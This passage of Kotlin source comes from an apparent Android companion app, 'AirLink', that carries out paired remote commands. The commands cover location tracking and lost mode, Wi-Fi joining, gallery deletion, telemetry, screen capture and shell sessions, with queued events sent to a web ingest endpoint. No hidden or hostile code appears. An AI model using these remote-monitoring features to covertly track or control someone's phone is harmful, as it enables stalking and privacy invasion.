                    val source = params.optString("source", "manual")
                    val res = LocationController.captureCurrent(ctx, highAccuracy, timeoutSec, source)
                    lastLocationSentAt.set(System.currentTimeMillis())
                    AirLinkState.addLog(
                        "Captured location (${String.format(java.util.Locale.US, "%.5f, %.5f", res.optDouble("latitude"), res.optDouble("longitude"))})"
                    )
                    res
                }
                "location.start" -> {
                    val intervalSec = params.optInt("intervalSec", 10).coerceIn(3, 300)
                    val lostModeParam = if (params.has("lostMode")) params.optBoolean("lostMode") else null
                    if (lostModeParam != null) {
                        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
                        prefs.edit().putBoolean(AirLinkService.PREF_LOC_LOST_MODE, lostModeParam).apply()
                    }
                    val source = if (lostModeParam == true || isLostModeEnabled(ctx)) "lost_mode" else "live"
                    startLiveLocationStream(ctx, intervalSec, source)
                    LocationController.getStatusJson(
                        ctx,
                        lostMode = isLostModeEnabled(ctx),
                        autoBeaconEnabled = isAutoBeaconEnabled(ctx),
                        intervalSec = getLocationIntervalSec(ctx)
                    )
                }
                "location.stop" -> {
                    val disableLostMode = params.optBoolean("disableLostMode", false)
                    if (disableLostMode) {
                        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
                        prefs.edit().putBoolean(AirLinkService.PREF_LOC_LOST_MODE, false).apply()
                    }
                    stopLiveLocationStream(ctx)
                    LocationController.getStatusJson(
                        ctx,
                        lostMode = isLostModeEnabled(ctx),
                        autoBeaconEnabled = isAutoBeaconEnabled(ctx),
                        intervalSec = getLocationIntervalSec(ctx)
                    )
                }
                "location.config" -> {
                    val autoBeacon = if (params.has("autoBeaconEnabled")) params.optBoolean("autoBeaconEnabled") else null
                    val lostModeParam = if (params.has("lostMode")) params.optBoolean("lostMode") else null
                    val intervalParam = if (params.has("intervalSec")) params.optInt("intervalSec") else null
                    setLocationConfig(ctx, autoBeacon, lostModeParam, intervalParam)
                }
                "location.status" -> {
                    LocationController.getStatusJson(
                        ctx,
                        lostMode = isLostModeEnabled(ctx),
                        autoBeaconEnabled = isAutoBeaconEnabled(ctx),
                        intervalSec = getLocationIntervalSec(ctx)
                    )
                }
                "offline.status" -> {
                    OfflineEventStore.get(ctx).stats()
                }
                "offline.flush" -> {
                    flushOfflineQueue(ctx)
                    OfflineEventStore.get(ctx).stats()
                }
                "offline.clear" -> {
                    val fromMs = if (params.has("from") && !params.isNull("from")) params.optLong("from") else null
                    val toMs = if (params.has("to") && !params.isNull("to")) params.optLong("to") else null
                    val deleted = OfflineEventStore.get(ctx).deleteByDateRange(fromMs, toMs)
                    val remaining = OfflineEventStore.get(ctx).count()
                    AirLinkState.updateOfflineQueueCount(remaining)
                    JSONObject().put("deleted", deleted).put("queuedCount", remaining)
                }
                "settings.get" -> SettingsController.get(ctx)
                "settings.set" -> SettingsController.set(ctx, params)
                "settings.torch" -> SettingsController.torch(ctx, params.optBoolean("enabled", false))
                "settings.buzz" -> SettingsController.buzz(ctx, params.optLong("durationMs", 600L))
                "settings.open" -> SettingsController.openSystemSettings(ctx, params.optString("target", "main"))
                "wifi.scan" -> RadioSensorsController.scanWifi(ctx)
                "wifi.connect" -> RadioSensorsController.connectWifi(
                    ctx,
                    params.getString("ssid"),
                    params.optString("password", ""),
                    params.optString("security", "WPA2")
                )
                "wifi.open_panel" -> RadioSensorsController.openWifiPanel(ctx)
                "bluetooth.scan" -> RadioSensorsController.scanBluetooth(ctx)
                "bluetooth.open_panel" -> RadioSensorsController.openBluetoothSettings(ctx)
                "sensors.read" -> RadioSensorsController.readSensors(ctx)
                "media.now_playing" -> MediaSessionController.getState(ctx)
                "media.control" -> MediaSessionController.control(
                    ctx,
                    params.optString("action", "toggle"),
                    params.optString("packageName", "").ifBlank { null },
                    if (params.has("positionMs") && !params.isNull("positionMs")) params.optLong("positionMs") else null,
                    if (params.has("volume") && !params.isNull("volume")) params.optInt("volume") else null
                )
                "gallery.list" -> GalleryController.list(
                    ctx,
                    category = params.optString("category", "all"),
                    album = params.optString("album", "").ifBlank { null },
                    query = params.optString("query", "").ifBlank { null },
                    offset = params.optInt("offset", 0),
                    limit = params.optInt("limit", 60)
                )
                "gallery.delete" -> GalleryController.delete(
                    ctx,
                    paths = params.optJSONArray("paths"),
                    ids = params.optJSONArray("ids")
                )
                else -> throw UnsupportedOperationException("Unknown RPC method: $method")
            }

            sendRaw(
                JSONObject()
                    .put("type", "rpc_res")
                    .put("id", id)
                    .put("ok", true)
                    .put("result", result)
            )
        } catch (t: Throwable) {
            AirLinkState.addLog("RPC error ($method): ${t.message}")
            sendRaw(
                JSONObject()
                    .put("type", "rpc_res")
                    .put("id", id)
                    .put("ok", false)
                    .put("error", t.message ?: "Execution failed")
            )
        }
    }

    private fun ensureScreenProjectionGrant(ctx: Context) {
        if (AirLinkState.projectionResultData != null) return
        val latch = CountDownLatch(1)
        var granted = false
        AirLinkState.onProjectionResultCallback = { ok ->
            granted = ok
            latch.countDown()
        }
        val promptIntent = Intent(ctx, ScreenCapturePromptActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        ctx.startActivity(promptIntent)
        val completed = latch.await(25, TimeUnit.SECONDS)
        if (!completed || !granted) {
            AirLinkState.onProjectionResultCallback = null
            throw IllegalStateException("Screen capture permission not granted on phone")
        }
    }

    private fun startTelemetryLoop() {
        stopTelemetryLoop()
        val ctx = appContext ?: return
        telemetryTask = scheduler.scheduleAtFixedRate({
            if (!paired.get()) return@scheduleAtFixedRate
            try {
                val telemetry = TelemetryController.collect(ctx)
                sendEvent("telemetry.update", telemetry)
            } catch (_: Throwable) {
            }
        }, 1, 4, TimeUnit.SECONDS)
    }

    private fun stopTelemetryLoop() {
        telemetryTask?.cancel(true)
        telemetryTask = null
    }

    private fun startLocationBeaconLoop(ctx: Context) {
        stopLocationBeaconLoop()
        if (!isAutoBeaconEnabled(ctx) && !isLostModeEnabled(ctx)) return
        val intervalSec = getLocationIntervalSec(ctx).toLong()
        locationBeaconTask = scheduler.scheduleAtFixedRate({
            if (locationStreaming.get()) return@scheduleAtFixedRate
            if (!LocationController.hasAnyLocation(ctx)) return@scheduleAtFixedRate
            val minGapMs = (intervalSec * 1000L) - 2000L
            if (System.currentTimeMillis() - lastLocationSentAt.get() < minGapMs) return@scheduleAtFixedRate
            try {
                val src = if (isLostModeEnabled(ctx)) "lost_mode" else "auto"
                val loc = LocationController.captureCurrent(ctx, highAccuracy = isLostModeEnabled(ctx), timeoutSec = 10, source = src)
                val ts = loc.optLong("ts", System.currentTimeMillis())
                lastLocationSentAt.set(ts)
                sendOrQueueEvent(
                    ctx,
                    "location.update",
                    loc,
                    eventKey = loc.optString("id", "${ts}-loc"),
                    ts = ts
                )
            } catch (_: Throwable) {
            }
        }, 3L, intervalSec, TimeUnit.SECONDS)
    }

    private fun stopLocationBeaconLoop() {
        locationBeaconTask?.cancel(true)
        locationBeaconTask = null
    }

    private fun startOfflineSyncLoop(ctx: Context) {
        offlineSyncTask?.cancel(false)
        offlineSyncTask = scheduler.scheduleAtFixedRate({
            if (OfflineEventStore.get(ctx).count() > 0) {
                flushOfflineQueue(ctx)
            }
        }, 15L, 35L, TimeUnit.SECONDS)
    }

    private fun sendOrQueueEvent(
        ctx: Context,
        event: String,
        data: JSONObject,
        eventKey: String = "${System.currentTimeMillis()}-${UUID.randomUUID()}",
        ts: Long = System.currentTimeMillis()
    ) {
        val store = OfflineEventStore.get(ctx)
        val useQueue = e2eeSession?.isActive() != true
        if (useQueue) {
            store.enqueue(eventKey, event, data, ts)
            AirLinkState.updateOfflineQueueCount(store.count())
        }
        if (paired.get() && webSocket != null) {
            val envelope = JSONObject()
                .put("type", "event")
                .put("event", event)
                .put("data", data)
                .put("ts", ts)
            if (useQueue) {
                envelope.put("_queueId", eventKey)
            }
            sendRaw(envelope)
        }
    }

    private fun flushOfflineQueue(ctx: Context) {
        if (!flushInFlight.compareAndSet(false, true)) return
        try {
            val store = OfflineEventStore.get(ctx)
            val batch = store.peekBatch(35)
            if (batch.isEmpty()) {
                AirLinkState.updateOfflineQueueCount(0)
                return
            }

            if (paired.get() && webSocket != null) {
                val arr = JSONArray()
                for (item in batch) {
                    arr.put(
                        JSONObject()
                            .put("queueId", item.eventKey)
                            .put("event", item.eventName)
                            .put("data", item.payload)
                            .put("ts", item.ts)
                    )
                }
                val ok = sendRaw(JSONObject().put("type", "sync_batch").put("events", arr))
                if (ok) {
                    return
                }
            }

            // Fallback: POST directly to website HTTP ingest endpoints if relay WebSocket is down
            flushViaHttpIngest(ctx, batch, store)
        } finally {
            flushInFlight.set(false)
        }
    }

    private fun flushViaHttpIngest(
        ctx: Context,
        batch: List<QueuedDeviceEvent>,
        store: OfflineEventStore
    ) {
        val prefs = ctx.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val savedId = currentDeviceId.ifBlank { prefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty() }
        val savedSecret = currentDeviceSecret.ifBlank { prefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty() }
        val bootstrapRaw = BuildConfig.AIRLINK_BOOTSTRAP_URL.trim()
        if (bootstrapRaw.isEmpty()) return

        val ingestUrls = bootstrapRaw
            .split(',')
            .map { it.trim() }
            .filter { it.isNotEmpty() }
            .map { ep ->
                if (ep.contains("/api/device-link/bootstrap")) {
                    ep.replace("/api/device-link/bootstrap", "/api/device-link/ingest")
                } else {
                    "${ep.trimEnd('/')}/api/device-link/ingest"
                }
            }
            .distinct()
        if (ingestUrls.isEmpty()) return

        val arr = JSONArray()
        for (item in batch) {
            arr.put(
                JSONObject()
                    .put("queueId", item.eventKey)
                    .put("event", item.eventName)
                    .put("data", item.payload)
                    .put("ts", item.ts)
            )
        }

        val bodyJson = JSONObject()
            .put("device", TelemetryController.deviceIdentity(ctx))
            .put("events", arr)
            .apply {
                if (savedId.isNotEmpty()) put("deviceId", savedId)
                if (savedSecret.isNotEmpty()) put("deviceSecret", savedSecret)
            }

        val httpClient = client.newBuilder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .build()
        val mediaType = "application/json; charset=utf-8".toMediaType()

        for (url in ingestUrls) {
            try {
                val req = Request.Builder()
                    .url(url)
                    .post(bodyJson.toString().toRequestBody(mediaType))
                    .build()
                httpClient.newCall(req).execute().use { resp ->
                    if (!resp.isSuccessful) return@use
                    val raw = resp.body?.string().orEmpty()
                    val res = JSONObject(raw)
                    if (!res.optBoolean("ok", false)) return@use
                    val ackArr = res.optJSONArray("ackedIds")
                    if (ackArr != null && ackArr.length() > 0) {
                        val keys = mutableListOf<String>()
                        for (i in 0 until ackArr.length()) {
                            ackArr.optString(i, "").takeIf { it.isNotEmpty() }?.let { keys.add(it) }
                        }
                        if (keys.isNotEmpty()) {
                            store.ackByKeys(keys)
                            val remaining = store.count()
                            AirLinkState.updateOfflineQueueCount(remaining)
                            AirLinkState.addLog("Synced ${keys.size} offline event(s) to website")
                        }
                    }
                    return
                }
            } catch (_: Throwable) {
            }
        }
    }

    private fun stopStreams() {
        cameraStreaming.set(false)
        screenStreaming.set(false)
        audioRecording.set(false)
        audioLiveStreaming.set(false)
        locationStreaming.set(false)
        cameraStreamer?.stop()
        audioLiveStreamer?.stop()
        screenStreamer?.stop()
        audioRecorder?.abort()
        ShellController.closeSession()
        appContext?.let { LocationController.stopLiveTracking(it) }
        releaseMediaWakeLock()
    }

    private fun sendEvent(event: String, data: JSONObject) {
        sendRaw(
            JSONObject()
                .put("type", "event")
                .put("event", event)
                .put("data", data)
                .put("ts", System.currentTimeMillis())
        )
    }

    private fun sendRaw(obj: JSONObject): Boolean {
        return try {
            val session = e2eeSession
            val outbound = if (session != null && session.isActive()) {
                session.encrypt(obj.toString())?.toString() ?: obj.toString()
            } else {
                obj.toString()
            }
            webSocket?.send(outbound) == true
        } catch (_: Throwable) {
            false
        }
    }
}
